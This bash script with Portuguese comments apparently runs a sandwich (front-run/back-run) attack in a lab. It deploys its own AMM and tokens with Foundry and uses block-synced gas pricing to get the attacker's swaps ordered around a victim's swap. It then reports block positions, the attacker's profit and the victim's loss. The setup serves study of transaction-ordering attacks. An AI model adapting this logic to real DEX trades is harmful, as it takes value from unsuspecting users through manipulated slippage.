#!/usr/bin/env bash
# Sanduiche sincronizado com o bloco: as 3 transacoes saem logo apos um bloco novo,
# com gas da vitima = media da rede, front-run = media +20%, back-run abaixo da vitima.
set -euo pipefail
cd "$(dirname "$0")/.."
set -a; source .env; set +a

VICT_IN=${VICT_IN:-50000}   # troca da vitima (TKA)
ATT_IN=${ATT_IN:-20000}     # capital do atacante (TKA)
SLIP=${SLIP:-5}             # tolerancia de slippage da vitima (%)
BOOST=${BOOST:-20}          # front-run paga BOOST% a mais que a vitima
BACK=${BACK:-80}            # back-run paga BACK% do gas da vitima
export VICT_IN ATT_IN

mkdir -p results
LOG="results/run_$(date +%Y%m%d_%H%M%S).txt"
exec > >(tee "$LOG") 2>&1
echo "Parametros: vitima=$VICT_IN atacante=$ATT_IN slippage=${SLIP}% boost=${BOOST}% back=${BACK}%"

echo; echo "== 1) Deploy limpo e preparacao =="
OUT=$(forge script script/Setup.s.sol --rpc-url "$RPC_URL" --broadcast --slow -vv 2>&1) || { echo "$OUT"; exit 1; }
TKA=$(echo "$OUT" | awk '/TokenA:/{print $2}')
TKB=$(echo "$OUT" | awk '/TokenB:/{print $2}')
AMM=$(echo "$OUT" | awk '/AMM:/{print $2}')
[ -n "$TKA" ] && [ -n "$TKB" ] && [ -n "$AMM" ] || { echo "$OUT"; echo "Nao achei os enderecos"; exit 1; }
echo "TokenA=$TKA"; echo "TokenB=$TKB"; echo "AMM=$AMM"

echo; echo "== 2) Gas de referencia (media da rede) =="
FEE=$(cast rpc eth_feeHistory '"0xa"' '"latest"' '[50]' --rpc-url "$RPC_URL" || true)
PRICES=$(echo "$FEE" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
    if isinstance(d, str): d = json.loads(d)
    base = [int(x, 16) for x in d["baseFeePerGas"][:-1]]
    tips = [int(r[0], 16) for r in d["reward"]]
    avg = sum(base)//len(base) + sum(tips)//len(tips)
    print(avg, max(base))
except Exception:
    print(0, 0)
')
read AVG MAXBASE <<< "$PRICES"
if [ "$AVG" = "0" ]; then AVG=$(cast gas-price --rpc-url "$RPC_URL"); MAXBASE=0; fi
read PV PF PB <<< "$(python3 -c "
avg, mb = $AVG, $MAXBASE
floor = max(mb * 2, 1)
pv = max(avg, floor)
print(pv, pv * (100 + $BOOST) // 100, max(pv * $BACK // 100, floor))
")"
echo "Gas medio da rede: $AVG wei"
echo "Vitima=$PV wei | Front-run=$PF wei (+${BOOST}%) | Back-run=$PB wei (${BACK}%)"

echo; echo "== 3) Calculo das quantidades (antes do ataque) =="
R0=$(cast call "$AMM" "reserve0()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
R1=$(cast call "$AMM" "reserve1()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
read ATT_WEI VICT_WEI MINOUT GOTB FAIR <<< "$(python3 -c "
r0, r1 = $R0, $R1
out = lambda a, ri, ro: a*997*ro // (ri*1000 + a*997)
a = $ATT_IN * 10**18; v = $VICT_IN * 10**18
fair = out(v, r0, r1)
minout = fair * (100 - $SLIP) // 100
gotb = out(a, r0, r1)
print(a, v, minout, gotb, fair)
")"
NA=$(cast nonce "$ADDR_ATTACKER" --rpc-url "$RPC_URL")
NV=$(cast nonce "$ADDR_VICTIM" --rpc-url "$RPC_URL")
echo "Vitima receberia sem ataque: $FAIR wei de TKB | minOut: $MINOUT"

echo; echo "== 4) Esperando um bloco novo e enviando as 3 transacoes =="
CUR=$(cast block-number --rpc-url "$RPC_URL")
while [ "$(cast block-number --rpc-url "$RPC_URL")" = "$CUR" ]; do sleep 0.3; done
echo "Bloco novo detectado, enviando (ultimo bloco visto: $(cast block-number --rpc-url "$RPC_URL"))"
SIG="swap(address,uint256,uint256)"
HV=$(cast send "$AMM" "$SIG" "$TKA" "$VICT_WEI" "$MINOUT" --private-key "$PK_VICTIM"   --rpc-url "$RPC_URL" --nonce "$NV"     --gas-limit 400000 --gas-price "$PV" --priority-gas-price "$PV" --async)
HF=$(cast send "$AMM" "$SIG" "$TKA" "$ATT_WEI" 0           --private-key "$PK_ATTACKER" --rpc-url "$RPC_URL" --nonce "$NA"     --gas-limit 400000 --gas-price "$PF" --priority-gas-price "$PF" --async)
HB=$(cast send "$AMM" "$SIG" "$TKB" "$GOTB" 0              --private-key "$PK_ATTACKER" --rpc-url "$RPC_URL" --nonce $((NA+1)) --gas-limit 400000 --gas-price "$PB" --priority-gas-price "$PB" --async)
echo "Vitima   : $HV"; echo "Front-run: $HF"; echo "Back-run : $HB"

echo; echo "== 5) Resultado (posicao no bloco) =="
python3 - "$RPC_URL" "$HF" "$HV" "$HB" << 'PY'
import sys, json, subprocess, time
rpc, names = sys.argv[1], ["Front-run", "Vitima", "Back-run"]
def receipt(h):
    for _ in range(60):
        r = subprocess.run(["cast", "receipt", h, "--json", "--rpc-url", rpc], capture_output=True, text=True)
        if r.returncode == 0 and r.stdout.strip():
            return json.loads(r.stdout)
        time.sleep(3)
    return None
rows = []
for n, h in zip(names, sys.argv[2:]):
    r = receipt(h)
    if not r:
        print(f"{n:10} {h} NAO CONFIRMOU em 3 min"); continue
    i = lambda k: int(str(r[k]), 0)
    rows.append((n, i("blockNumber"), i("transactionIndex"), i("status"), i("gasUsed"), i("effectiveGasPrice")))
    print(f"{n:10} bloco={i('blockNumber')} posicao={i('transactionIndex')} status={i('status')} gasUsed={i('gasUsed')} gasPrice={i('effectiveGasPrice')} wei")
    print(f"           {h}")
if len(rows) == 3:
    mesmo = len({x[1] for x in rows}) == 1
    ordem = rows[0][2] < rows[1][2] < rows[2][2]
    print(f"\nMesmo bloco: {'SIM' if mesmo else 'NAO'} | Ordem front<vitima<back: {'SIM' if ordem else 'NAO'}")
    if any(x[3] != 1 for x in rows): print("ATENCAO: alguma transacao falhou (status 0).")
PY

echo; echo "== 6) Saldos finais =="
SA=$(cast call "$TKA" "balanceOf(address)(uint256)" "$ADDR_ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')
SV=$(cast call "$TKB" "balanceOf(address)(uint256)" "$ADDR_VICTIM" --rpc-url "$RPC_URL" | awk '{print $1}')
python3 -c "
E=10**18; sa, sv, fair = $SA, $SV, $FAIR
print(f'Atacante TKA final: {sa/E:.2f} | lucro bruto: {sa/E - $ATT_IN:.2f} TKA')
print(f'Vitima TKB recebido: {sv/E:.2f} | sem ataque: {fair/E:.2f} | prejuizo: {(fair-sv)/E:.2f} TKB ({100*(fair-sv)/fair:.2f}%)')
"
echo; echo "Log salvo em $LOG"
